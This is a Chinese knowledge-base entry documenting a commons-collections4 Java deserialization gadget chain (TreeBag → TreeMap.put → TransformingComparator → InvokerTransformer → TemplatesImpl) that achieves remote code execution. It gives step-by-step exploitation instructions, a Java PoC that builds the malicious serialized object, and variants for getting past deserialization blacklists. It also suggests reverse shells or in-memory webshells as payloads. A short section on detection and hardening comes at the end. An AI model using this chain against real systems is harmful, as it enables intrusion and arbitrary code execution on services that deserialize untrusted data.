---
id: web-java-deser-commonscollections4-treebag-transformingcomparator-templatesimpl
title: commons-collections4 TreeBag 入口链：TreeBag.readObject → AbstractMapBag.doReadObject → TreeMap.put 比较触发 TransformingComparator → InvokerTransformer → TemplatesImpl
type: scenario
domain: web
path: web/java/deserialization/comparator
technique: cc4-treebag-treemap-transformingcomparator-templatesimpl
aliases:
- TreeBag 链
- TreeBag.readObject 触发 compare
- AbstractMapBag.doReadObject TreeMap.put
- CC4 TreeBag 入口变体
- TreeBag TransformingComparator TemplatesImpl
- TreeBag 反序列化 RCE
tags:
- java
- deserialization
- gadget
- commons-collections4
- treebag
- treemap
- transformingcomparator
- invokertransformer
- templatesimpl
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V774
  verified_at: '2026-11-14T17:35:34+08:00'
  notes: 已对照原文及 20 张截图核对：TreeBag.readObject 读流中 Comparator→doReadObject→TreeMap.put 首元素 compare(key,key)→TransformingComparator→InvokerTransformer(newTransformer)→TemplatesImpl 与图14/17/18/19/20 一致；POC 的 toString 占位+序列化前改 iMethodName 与原文一致。未实机复现（JDK17+ 内部 Xalan 边界为通用推断）。
---

## 一句话结论

commons-collections4 的 `org.apache.commons.collections4.bag.TreeBag` 在反序列化时是独立于 `PriorityQueue` 的另一个比较器触发入口：`TreeBag.readObject()` 从流里读出攻击者可控的 `Comparator`，用 `new TreeMap(comp)` 重建内部 map，再经父类 `AbstractMapBag.doReadObject()` 对每个元素执行 `map.put(obj, ...)`；`TreeMap.put` 在 root 为空时先做 `compare(key, key)` 类型检查，从而调用 `TransformingComparator.compare()` → `InvokerTransformer.transform()` → `TemplatesImpl.newTransformer()`，加载恶意字节码执行命令。当黑名单拦截了 `PriorityQueue`/`Heapify` 路径而没拦截 `TreeBag` 时，这条链可以绕过。

## 原理

- **入口**：`TreeBag.readObject(ObjectInputStream in)` 先 `in.defaultReadObject()`，再从流中 `readObject()` 取出一个 `Comparator`，调用 `super.doReadObject(new TreeMap(comp), in)`。comparator 完全来自序列化流，攻击者可控。
- **比较器落地**：`AbstractMapBag.doReadObject(Map, ObjectInputStream)` 读取 `entrySize`，循环读取每个元素 `obj` 与计数 `count`，执行 `map.put(obj, new AbstractMapBag.MutableInteger(count))`。此时 `map` 是刚用攻击者 comparator 构造的 `TreeMap`。
- **为什么 put 会比较**：`TreeMap.put(key, value)` 在 `root == null`（第一个元素）时先调用 `compare(key, key)` 做类型检查，再创建根节点；`compare` 在 `comparator != null` 时执行 `comparator.compare((K)k1, (K)k2)`。因此第一个被读出的元素就会进入攻击者 comparator 的 `compare`。
- **攻击段**：`TransformingComparator.compare(o1, o2)` 对两个参数分别调用 `transformer.transform(...)`；把 `InvokerTransformer` 作为 transformer 时，`transform(input)` 会用 `input.getClass()` 反射执行指定方法。构造时先用无害方法名（如 `toString`）让 `treeBag.add(obj)` 的阶段不产生副作用，序列化前反射把 `iMethodName` 改成 `newTransformer`；反序列化时 `compare(obj, obj)` 对放入的 `TemplatesImpl` 调用 `newTransformer()`，进入 `getTransletInstance() → defineTransletClasses() → defineClass()`，加载 `_bytecodes` 中的类并执行其静态初始化，完成 RCE。
- **与 PriorityQueue 入口的差异**：`PriorityQueue.heapify()` 需要 `size >= 2` 且有 `siftDown` 下标条件；`TreeBag` 只需在 bag 中放 1 个元素，`TreeMap.put` 的第一个元素必然触发 `compare(key, key)`，构造更简单，且不依赖 `PriorityQueue` 是否被黑名单拦截。

## 触发条件

- classpath 存在 commons-collections4（`TreeBag`、`TransformingComparator` 均来自该包）。
- 目标存在 Java 原生反序列化入口，未过滤 `TreeBag`、`TransformingComparator`、`InvokerTransformer`、`TemplatesImpl`。
- TemplatesImpl 变体要求 JVM 内部 Xalan 的 `TemplatesImpl` 可反射访问（JDK 8 常见；JDK 17+ 模块封装需换外部 Xalan 或其它 sink），且恶意类继承 `AbstractTranslet`。
- 攻击者能控制被序列化对象图（常见于存在反序列化功能点的场景）。

## 利用步骤

1. 生成继承 `AbstractTranslet` 的恶意类，在静态初始化块中执行命令，取字节码。
2. 构造 `TemplatesImpl`，反射设置 `_name`（非空）、`_class = null`、`_tfactory = new TransformerFactoryImpl()`、`_bytecodes = {{恶意类字节码}}`。
3. 构造无害 `InvokerTransformer("toString", null, null)`，包进 `TransformingComparator`。
4. `new TreeBag(transformingComparator)`，`treeBag.add(templatesImpl)`（此步 `TreeMap.put` 也会 compare，但方法名是 `toString`，无副作用）。
5. 反射把 `InvokerTransformer.iMethodName` 改为 `newTransformer`。
6. 序列化 `TreeBag`，发送到目标反序列化入口；触发链：`TreeBag.readObject → AbstractMapBag.doReadObject → TreeMap.put → TreeMap.compare → TransformingComparator.compare → InvokerTransformer.transform → TemplatesImpl.newTransformer`。
7. 仅在授权/隔离环境验证，命令可替换为反弹 shell 或内存马注入。

## PoC

```java
TemplatesImpl impl = new TemplatesImpl();
setField(impl, "_name", "demo");
setField(impl, "_class", null);
setField(impl, "_tfactory", new TransformerFactoryImpl());
setField(impl, "_bytecodes", new byte[][]{evilBytes});

InvokerTransformer it = new InvokerTransformer("toString", null, null);
TransformingComparator cmp = new TransformingComparator(it);
TreeBag bag = new TreeBag(cmp);
bag.add(impl);                       // add 阶段 compare 调用 toString，无副作用

setField(it, "iMethodName", "newTransformer");   // 序列化前切换目标方法
serialize(bag);                      // 目标端 readObject 触发 newTransformer
```

```text
ObjectInputStream.readObject()
  TreeBag.readObject()                       // 读流中 Comparator
    AbstractMapBag.doReadObject(new TreeMap(comp), in)
      TreeMap.put(obj, MutableInteger)       // root==null 时 compare(key,key)
        TreeMap.compare()
          TransformingComparator.compare(obj,obj)
            InvokerTransformer.transform(obj)  // iMethodName = newTransformer
              TemplatesImpl.newTransformer()
                TemplatesImpl.getTransletInstance()
                  TemplatesImpl.defineTransletClasses()
                    TemplatesImpl.defineClass() // 加载 _bytecodes，执行静态初始化
```

恶意类需继承 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet`，实现两个 `transform` 方法，在静态初始化块中执行命令。

## 变体与关联

- 攻击段变体：`InvokerTransformer` 换回 `ChainedTransformer`（`ConstantTransformer(Runtime.class)` + `getMethod/invoke/exec`）可直接执行 `Runtime.exec`，`ConstantTransformer` 会忽略 `compare` 传入的元素，元素可放任意可序列化对象。
- 攻击段变体：沿用 CC4 风格 `ConstantTransformer(TrAXFilter.class)` + `InstantiateTransformer(Templates, impl)`，由 `TreeBag` 入口触发同样成立。
- 同类入口：`PriorityQueue.heapify`（CC2/CC4 正典）、`TreeMap`/`TreeSet` 等所有在反序列化中调用比较器的方法都可作为入口；`TreeBag` 的独特价值是 `readObject` 直接从流中读出 comparator 并用其重建 `TreeMap`，入口语义直观且不依赖 `PriorityQueue` 的 size 条件。
- 关联：[[web-java-deser-commonscollections-cc2-chained-invoker-priorityqueue]]（PriorityQueue 入口 + InvokerTransformer 攻击段）、[[web-java-deser-commonscollections-cc4-priorityqueue-templatesimpl]]（ConstantTransformer/InstantiateTransformer + TemplatesImpl 攻击段）、[[web-java-deser-comparator-priorityqueue]]（比较器触发 toString 的通用构造）。
- 边界：commons-collections 3.x 无 `bag.TreeBag`（该入口为 collections4 独有）；`TransformingComparator` 为 collections4 独有；JEP 290 白名单会拦截；JDK 17+ 内部 Xalan 不可用。

## 检测与防御

- 检测：序列化流中出现 `org.apache.commons.collections4.bag.TreeBag`、`TransformingComparator`、`InvokerTransformer`、`TemplatesImpl` 的组合；反序列化后加载未知类、执行 `Runtime.exec` 或子进程创建。
- 修复：消除不可信 Java 原生反序列化；升级/移除 commons-collections4 相关 gadget 使用面。
- 加固：JEP 290 `ObjectInputFilter` 白名单拒绝 `TreeBag`、`TransformingComparator`、`InvokerTransformer`、`TemplatesImpl`、`TrAXFilter` 等非业务类；升级 JDK 并限制内部 Xalan 访问；对反序列化入口做签名与来源校验。
